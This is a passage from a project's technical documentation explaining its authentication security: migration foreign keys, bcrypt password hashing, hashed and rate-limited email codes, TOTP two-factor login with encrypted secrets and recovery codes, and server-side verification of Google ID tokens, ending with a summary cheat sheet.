await queryRunner.query(`ALTER TABLE "email_change_challenge" ADD CONSTRAINT "FK_email_change_challenge_user" FOREIGN KEY ("userId") REFERENCES "user"("id") ON DELETE CASCADE`);
await queryRunner.query(`ALTER TABLE "password_reset_token" ADD CONSTRAINT "FK_password_reset_token_user" FOREIGN KEY ("userId") REFERENCES "user"("id") ON DELETE CASCADE`);
```

1. **First, delete the orphan codes.** Postgres refuses to add a foreign key if one existing row already breaks it, so codes that point to a missing user are removed first. They are short-lived codes (5 minutes), so nothing useful is lost.
2. **Then add the two foreign keys**, with `ON DELETE CASCADE`.

The other auth tables already had the same rule, for example `totp_login_challenge` in `1795310000000-SecurityHardening.ts`:

```sql
ALTER TABLE "totp_login_challenge" ADD CONSTRAINT "FK_totp_login_challenge_user"
  FOREIGN KEY ("userId") REFERENCES "user"("id") ON DELETE CASCADE
```

### 7.6 Why the rule is in the migration and not in the entity

The entity (`password-reset-challenge.entity.ts`) keeps a plain `userId: number` column, like every auth table that has a foreign key. All the foreign keys of the project are written by hand in migrations.

So **do not use `migration:generate` as it is**. It compares the entities with the database, sees foreign keys that the entities do not describe, and writes `DROP CONSTRAINT` for them. Always read a generated migration before running it.

### 7.7 See it yourself

Open `psql` in the database container (the user and the database name are `DB_USERNAME` and `DB_NAME` from `.env`):

```bash
docker exec -it postgres psql -U irent_user -d irent
```

Then show the table. The foreign key is listed at the end:

```
irent=# \d password_reset_token
...
Foreign-key constraints:
    "FK_password_reset_token_user" FOREIGN KEY ("userId") REFERENCES "user"(id) ON DELETE CASCADE
```

### 7.8 In one sentence

A foreign key makes Postgres check that `userId` is a real user, and `ON DELETE CASCADE` makes it delete the user's codes when the user is deleted, so no row can ever point to a user who does not exist.

---

## 8. Passwords and the codes we send by email

### 8.1 A password is never saved, only its bcrypt hash

When you sign up, the backend does not save your password. It saves a **hash** made by `bcrypt`:

```ts
const passwordHash = await bcrypt.hash(data.password, 12);
// → "$2b$12$Nf3k...22 characters of salt...31 characters of hash"
```

- **A hash goes one way.** From the hash you cannot get the password back. If the database leaks, the passwords do not.
- **The salt.** bcrypt adds a random value (the salt) to every password before hashing, and keeps it inside the hash. Two users with the same password get two different hashes, so a list of hashes prepared in advance is useless.
- **The cost `12`.** bcrypt repeats its work `2^12` times on purpose. One check takes a fraction of a second: nothing for a user, but very slow for someone who tries millions of passwords.

At login, `bcrypt.compare` hashes what you typed with the salt from the saved hash, and compares:

```ts
const passwordMatches = await bcrypt.compare(data.password, user.passwordHash);
```

A wrong email and a wrong password both answer `401` with the same text, `Invalid contact or password`, so the login page does not say which emails have an account. (Today one of the two starts with a lowercase `i`: a small thing to make identical.)

### 8.2 Changing the password (logged in)

`PATCH /auth/password` with `currentPassword` and `newPassword`:

1. `JwtAuthGuard` checks that you are logged in.
2. The current password is checked with bcrypt. Someone who finds your computer unlocked still cannot change it.
3. The new password must be different, and it follows the password rule (section 6.6).
4. It is hashed, and `sessionVersion` goes up by one: **every other device is logged out** (section 5.5).
5. This tab gets a new cookie with the new `sessionVersion`, so you stay logged in here.

### 8.3 The codes we send by email: one pattern, three uses

Three features prove that you own an email address by sending it a code:

| Feature | Code | Sent to | Table |
|---|---|---|---|
| Sign-up (section 3) | 6 digits | the new address | `registration_session` |
| Forgot password | 6 digits | the account's address | `password_reset_token` |
| Change email | 8 digits | the **new** address | `email_change_challenge` |

All three follow the same rules:

| Rule | How | Why |
|---|---|---|
| Random code | `randomInt(...)` from `node:crypto` | `Math.random()` can be guessed; `crypto` cannot |
| Only the hash is saved | `sha256()` of the code, mixed with the user ID (or the sign-up session token) | someone who reads the database still does not see the code |
| Compared in constant time | `safeEqual(saved, sha256(...))` | the answer time does not tell how much of the code was right |
| Expires after 5 minutes | `expiresAt` | an old email in an inbox is useless |
| 5 tries | `attempts` | 5 guesses out of a million codes is almost nothing |
| 2 minutes between two codes | `VERIFICATION_RESEND_COOLDOWN_MS` | nobody can flood an inbox |
| Mail cannot be sent → `503` | the saved code is deleted | the user can try again at once |

Why a hash and not encryption: we never need to read the code again, only to check that a new one is the same. A hash is enough, and it cannot be reversed.

### 8.4 Forgot password: three requests

You are not logged in, so the code and a second token replace the cookie:

![Forgot password in three requests](diagrams/password-reset-flow.svg)


1. `POST /auth/password/reset/request` with `email`. The backend saves the hash of a 6-digit code and emails the code.
2. `POST /auth/password/reset/verify` with `email` and `code`. If the code is right, the backend answers a **`grantToken`**: 32 random bytes, saved as a hash. The code is now marked `used`, so it cannot be used twice.
3. `POST /auth/password/reset` with `email`, `grantToken` and `newPassword`. The backend checks the grant, saves the new bcrypt hash, raises `sessionVersion` (every device is logged out), deletes the row, and emails "your password was reset".

Why a `grantToken` between steps 2 and 3: the code says "you own this inbox"; the grant carries that proof to the next request **without sending the code again**. The page keeps it only in memory.

The counter is increased in **one SQL query** that also checks the limit (`increment ... WHERE attempts < 5`). Two requests sent at the same time cannot both pass the fifth try.

### 8.5 Changing the email

1. `POST /auth/email/change/start` with the new `email` and `currentPassword`. The password is checked, the email must not belong to another account (`409`), and an 8-digit code goes to the **new** address.
2. `POST /auth/email/change/verify` with `code`. The email is changed, and a message goes to the **old** address: "your email was changed". If it was not you, you know at once.

If two people try to take the same new email at the same moment, the `UNIQUE` rule in Postgres refuses the second one, and the backend answers `409` instead of `500` (error `23505`).

### 8.6 In one sentence

Passwords are saved only as salted bcrypt hashes, and every code we email is random, saved only as a SHA-256 hash, compared in constant time, valid for 5 minutes and 5 tries, and changing or resetting the password raises `sessionVersion` so every other device is logged out.

---

## 9. Two-factor authentication (TOTP)

### 9.1 The idea

A password is **something you know**. If it is stolen, the thief is in. Two-factor authentication adds **something you have**: your phone. To log in you need both.

Our second factor is **TOTP** (Time-based One-Time Password, RFC 6238), the 6-digit code that changes every 30 seconds in apps like Google Authenticator.

### 9.2 How the phone and the server agree without talking

At setup, the server and the phone share **one secret**. After that, they never talk again. Each one computes the code alone:

1. **The step.** Time is cut into 30-second steps: `step = Math.floor(now_in_seconds / 30)`. Both clocks give the same step.
2. **The code.** `HMAC-SHA1(secret, step)`, cut down to 6 digits.

Same secret + same step = same code, on both sides. Someone without the secret cannot compute it, and a code is useless 30 seconds later.

![The phone and the server get the same code without talking](diagrams/totp-shared-secret.svg)

We do not write this math ourselves: the **otplib** library does it, following the RFC:

```ts
function computeTotp(secret: string, counter: number): string {
  return generateSync({
    secret, crypto: totpCrypto, base32,
    algorithm: 'sha1', digits: 6, period: 30,
    epoch: counter * TOTP_INTERVAL,   // the start of the step, in seconds
  });
}
```

### 9.3 Turning 2FA on: two requests

**Request 1: `POST /auth/2fa/totp/setup`** with `currentPassword`.

1. The password is checked again (section 8.2).
2. The backend creates the secret: **20 random bytes**, written in **Base32** (only `A–Z` and `2–7`), so it fits in a QR code and can be typed by hand:
   ```ts
   generateSecret(length = 20): string {
     return base32.encode(crypto.randomBytes(length));
   }
   ```
3. It saves it, **encrypted** (section 9.6), in `totp_enrollment`, with a random setup `token` (saved as a hash), 5 minutes to finish, and 5 tries.
4. It answers the `token`, the secret, and the link for the QR code:
   ```
   otpauth://totp/iRent:you%40gmail.com?secret=AWCVAQ2B3BRI6VOI6PJQUVZ7ZRZDD2N2&issuer=iRent
   ```
   The link is built by otplib (`generateTOTP`). The frontend draws it as a QR code with `qrcode.react`.

**Request 2: `POST /auth/2fa/totp/verify-setup`** with `token` and `code`.

You scan the QR code and type the code your phone shows. This proves the phone really has the secret **before** 2FA is turned on, so nobody gets locked out by a bad scan. If the code is right:

- the secret moves to the user's row (`totpSecretEncrypted`) and `totpEnabled` becomes `true`;
- 8 **recovery codes** are created (section 9.7) and shown **once**.

### 9.4 The window: ±1 step

Typing takes time, and phone clocks are not perfect. The code you read at 10:00:28 can reach the server at 10:00:33, already in the next step. So the server accepts the codes of the **previous, current and next** step:

```ts
findTokenStep(secret: string, token: string): number | null {
  const currentStep = getCurrentTimeStep();
  for (let i = -TOTP_WINDOW; i <= TOTP_WINDOW; i++) {   // -1, 0, +1
    if (computeTotp(secret, currentStep + i) === token) return currentStep + i;
  }
  return null;
}
```

It returns **which step** the code belongs to. The next part needs that number.

![Which TOTP codes the server accepts](diagrams/totp-window.svg)

### 9.5 One code, one login

A code stays inside the window for about 90 seconds. Without a rule, someone who saw it (over your shoulder, on a fake page) could use it again during that time. So the user row keeps `totpLastUsedStep`, the step of the last code used, and login accepts only a **newer** step:

```ts
const step = this.totpService.findTokenStep(secret, code);
const lastUsedStep = Number(user.totpLastUsedStep ?? -1);
let isValid = step !== null && step > lastUsedStep;
...
user.totpLastUsedStep = step.toString();   // the step of THIS code
```

`>` and not `===`: a code from an **older** step than the last one used is refused too.

### 9.6 Why the secret is encrypted, not hashed

The password is hashed because we only need to **compare** it. The TOTP secret is different: the server must **read** it to compute the codes. So it is encrypted with **AES-256-GCM** (Node's built-in `crypto`), with the key `TOTP_ENCRYPTION_KEY` from `.env`:

| Part | Size | Role |
|---|---|---|
| key | 32 bytes, from `.env` | never in the database |
| IV | 12 random bytes, new each time | the same secret never gives the same result twice |
| tag | 16 bytes | proves that nobody changed the saved value; if it was changed, decrypting fails |

The database keeps `base64(IV + tag + encrypted secret)`. A copy of the database alone is useless without the key.

### 9.7 Recovery codes

If you lose your phone, a **recovery code** replaces the 6-digit code once.

- 8 codes, each **16 random bytes** written as 32 hex characters (`C3C3C3C3...`).
- Saved only as SHA-256 hashes, in `totp_recovery_codes`. 128 random bits cannot be guessed, so a fast hash is enough here (unlike a password).
- **Used only once.** One SQL query marks the code used, and only if it was not used yet:
  ```ts
  update({ userId, codeHash: sha256(normalized), used: false }, { used: true, usedAt: new Date() });
  // affected = 1 → OK.  affected = 0 → wrong or already used.
  ```
  Two requests with the same code at the same moment: only one can change the row.
- `POST /auth/2fa/totp/regenerate-recovery` (with the password) deletes the old codes and makes 8 new ones.

### 9.8 Login with 2FA on

![Login with 2FA on](diagrams/totp-login-flow.svg)

1. `POST /auth/login` with the right password. **No cookie yet.** The answer is:
   ```json
   {"requiresTwoFactor": true, "challengeToken": "9b1e…", "message": "TOTP verification required"}
   ```
   The backend saves the hash of `challengeToken` in `totp_login_challenge`: valid 5 minutes, 5 tries.
2. `POST /auth/2fa/totp/login/verify` with `challengeToken` and `code` (a 6-digit code or a recovery code). If it is right, the challenge is deleted and the **cookie is set**.

The same happens with the Google button (section 10): a Google login also asks for the code when 2FA is on.

The `challengeToken` proves that step 1 (the password) was passed. Without it, someone could skip the password and only guess codes.

### 9.9 Turning 2FA off

`POST /auth/2fa/totp/disable` with `currentPassword` and `code` (or a recovery code). Both are needed: a stolen password alone, or a stolen phone alone, cannot turn it off. The secret, the recovery codes and `totpLastUsedStep` are deleted.

### 9.10 In one sentence

The phone and the server share one secret and each compute `HMAC-SHA1(secret, 30-second step)` with otplib; the server accepts the previous, current and next step but never a step at or before the last one used, keeps the secret encrypted with AES-256-GCM, and gives 8 single-use recovery codes for a lost phone.

---

## 10. Google sign-in

### 10.1 What the Google button gives us

When you click the Google button, Google (not our site) asks for your Google password. Then the button gives the frontend a **`credential`**: an **ID token**, a JWT **signed by Google**, that says:

```json
{
  "iss": "https://accounts.google.com",   // who made it
  "aud": "<our GOOGLE_CLIENT_ID>",        // which site it is for
  "sub": "1098765432101234567890",        // the Google account's ID
  "email": "you@gmail.com",
  "email_verified": true,
  "exp": 1797006426                       // valid about one hour
}
```

The frontend sends it to the backend as `credential`. We never see the Google password.

### 10.2 Why the backend checks it again

Anyone can send any JSON to our API. If the backend trusted `{"email": "you@gmail.com"}` from the browser, anyone could log in as you. So the backend checks the token itself, with `google-auth-library`:

```ts
const ticket = await client.verifyIdToken({ idToken: credential, audience: clientId });
const payload = ticket.getPayload();
if (!payload || !payload.sub || !payload.email || payload.email_verified !== true) throw ...
```

`verifyIdToken` checks:

| Check | It refuses |
|---|---|
| The signature, with Google's public keys | a token made or changed by someone else |
| `iss` is Google | a token from another issuer |
| `aud` is **our** `GOOGLE_CLIENT_ID` | a real Google token made for another site |
| `exp` is not passed | an old token |

Then our own code also asks `email_verified === true`.

![Google sign-in: the backend checks Google's signature](diagrams/google-id-token.svg)

**Compare with our own JWT (section 4.2):** our token is signed with **one secret** (`JWT_SECRET`) that only our backend knows. Google signs with a **private key** and publishes the **public key**: everyone can check the signature, but only Google can make one.

### 10.3 Who you are: `sub`, not the email

The user row keeps `googleId` = the token's `sub`. A Google account's `sub` never changes, but its email can. So login looks for the **`googleId`**, not the email.

### 10.4 The three places the token is used

| Route | What happens |
|---|---|
| Sign-up: `POST /auth/register/start` with `credential` | the sign-up session starts with the email from Google, already verified, so the email code steps are skipped (sections 3.10 and 6.7) |
| `POST /auth/google/login` | finds the user by `googleId`; if 2FA is on, asks for the code (section 9.8); if nobody is found, says why: `GOOGLE_ACCOUNT_NOT_REGISTERED` (no account with this email) or `GOOGLE_ACCOUNT_NOT_LINKED` (an account exists but was made with a password) |
| `POST /auth/google/link` (logged in) | connects Google to an existing account; needs the **current password**, and the 2FA code if 2FA is on; answers `409` if this Google account already belongs to another user |

Why linking asks for the password: without it, someone who finds your computer unlocked could connect **their** Google account to yours and log in with it later.

### 10.5 In one sentence

The Google button gives an ID token signed by Google; the backend checks its signature, issuer, audience and expiry with `google-auth-library`, requires a verified email, and recognises the user by the Google `sub`, never by the email sent from the browser.

---

## Defense cheat sheet

Every section in one sentence, in reading order.

1. **[The path of a request](#1-how-a-request-reaches-the-backend).** The browser talks only to nginx, on port 8443 and over HTTPS; nginx decrypts the request and forwards it in plain HTTP over the private Docker network, and it is the only way in, because it is the only service with an open port.
2. **[Inside the backend](#2-inside-the-backend-the-steps-of-a-request).** NestJS sends every request through the same line of steps (middleware, guards, interceptors, pipes, then the controller), and `cookieParser` turns the `Cookie` text into `request.cookies` so that the guard can find the token.
3. **[Sign-up](#3-sign-up-step-by-step-with-curl).** Sign-up is four requests linked by one `sessionId`; the account exists only after the last one, which also sets the login cookie, and expected mistakes come back as HTTP `200` with `"ok":false` so the console stays clean.
4. **[The cookie and the token](#4-the-login-cookie-and-the-token).** The JWT in the cookie says who you are and its signature stops anyone from changing it; HttpOnly keeps it away from scripts, Secure keeps it on HTTPS, Path sends it to the API and the chat, and SameSite=Lax stops other websites from using it.
5. **[Guards](#5-guards-who-may-use-a-route).** `JwtAuthGuard` checks the cookie, the signature, the user ID and the `sessionVersion` before any protected controller runs, and raising `sessionVersion` (logout, password change or reset) kills every older token at once.
6. **[Pipes and DTOs](#6-pipes-and-dto-validation-is-the-data-ok).** The DTO describes what a body must look like, and the global `ValidationPipe` checks every body against it before the controller runs: it trims, checks every rule, removes unknown fields, and answers `400` if something is wrong.
7. **[Foreign keys](#7-foreign-keys-and-on-delete-cascade).** A foreign key makes Postgres check that `userId` is a real user, and `ON DELETE CASCADE` deletes the user's codes with the user, so no row can point to a user who does not exist.
8. **[Passwords and emailed codes](#8-passwords-and-the-codes-we-send-by-email).** Passwords are saved only as salted bcrypt hashes, and every code we email is random, saved only as a SHA-256 hash, compared in constant time, valid for 5 minutes and 5 tries, and a password change or reset raises `sessionVersion` so every other device is logged out.
9. **[Two-factor authentication](#9-two-factor-authentication-totp).** The phone and the server share one secret and each compute `HMAC-SHA1(secret, 30-second step)` with otplib; the server accepts the previous, current and next step but never a step at or before the last one used, keeps the secret encrypted with AES-256-GCM, and gives 8 single-use recovery codes.
10. **[Google sign-in](#10-google-sign-in).** The backend checks Google's ID token (signature, issuer, audience, expiry) with `google-auth-library`, requires a verified email, and recognises the user by the Google `sub`, never by an email sent from the browser.
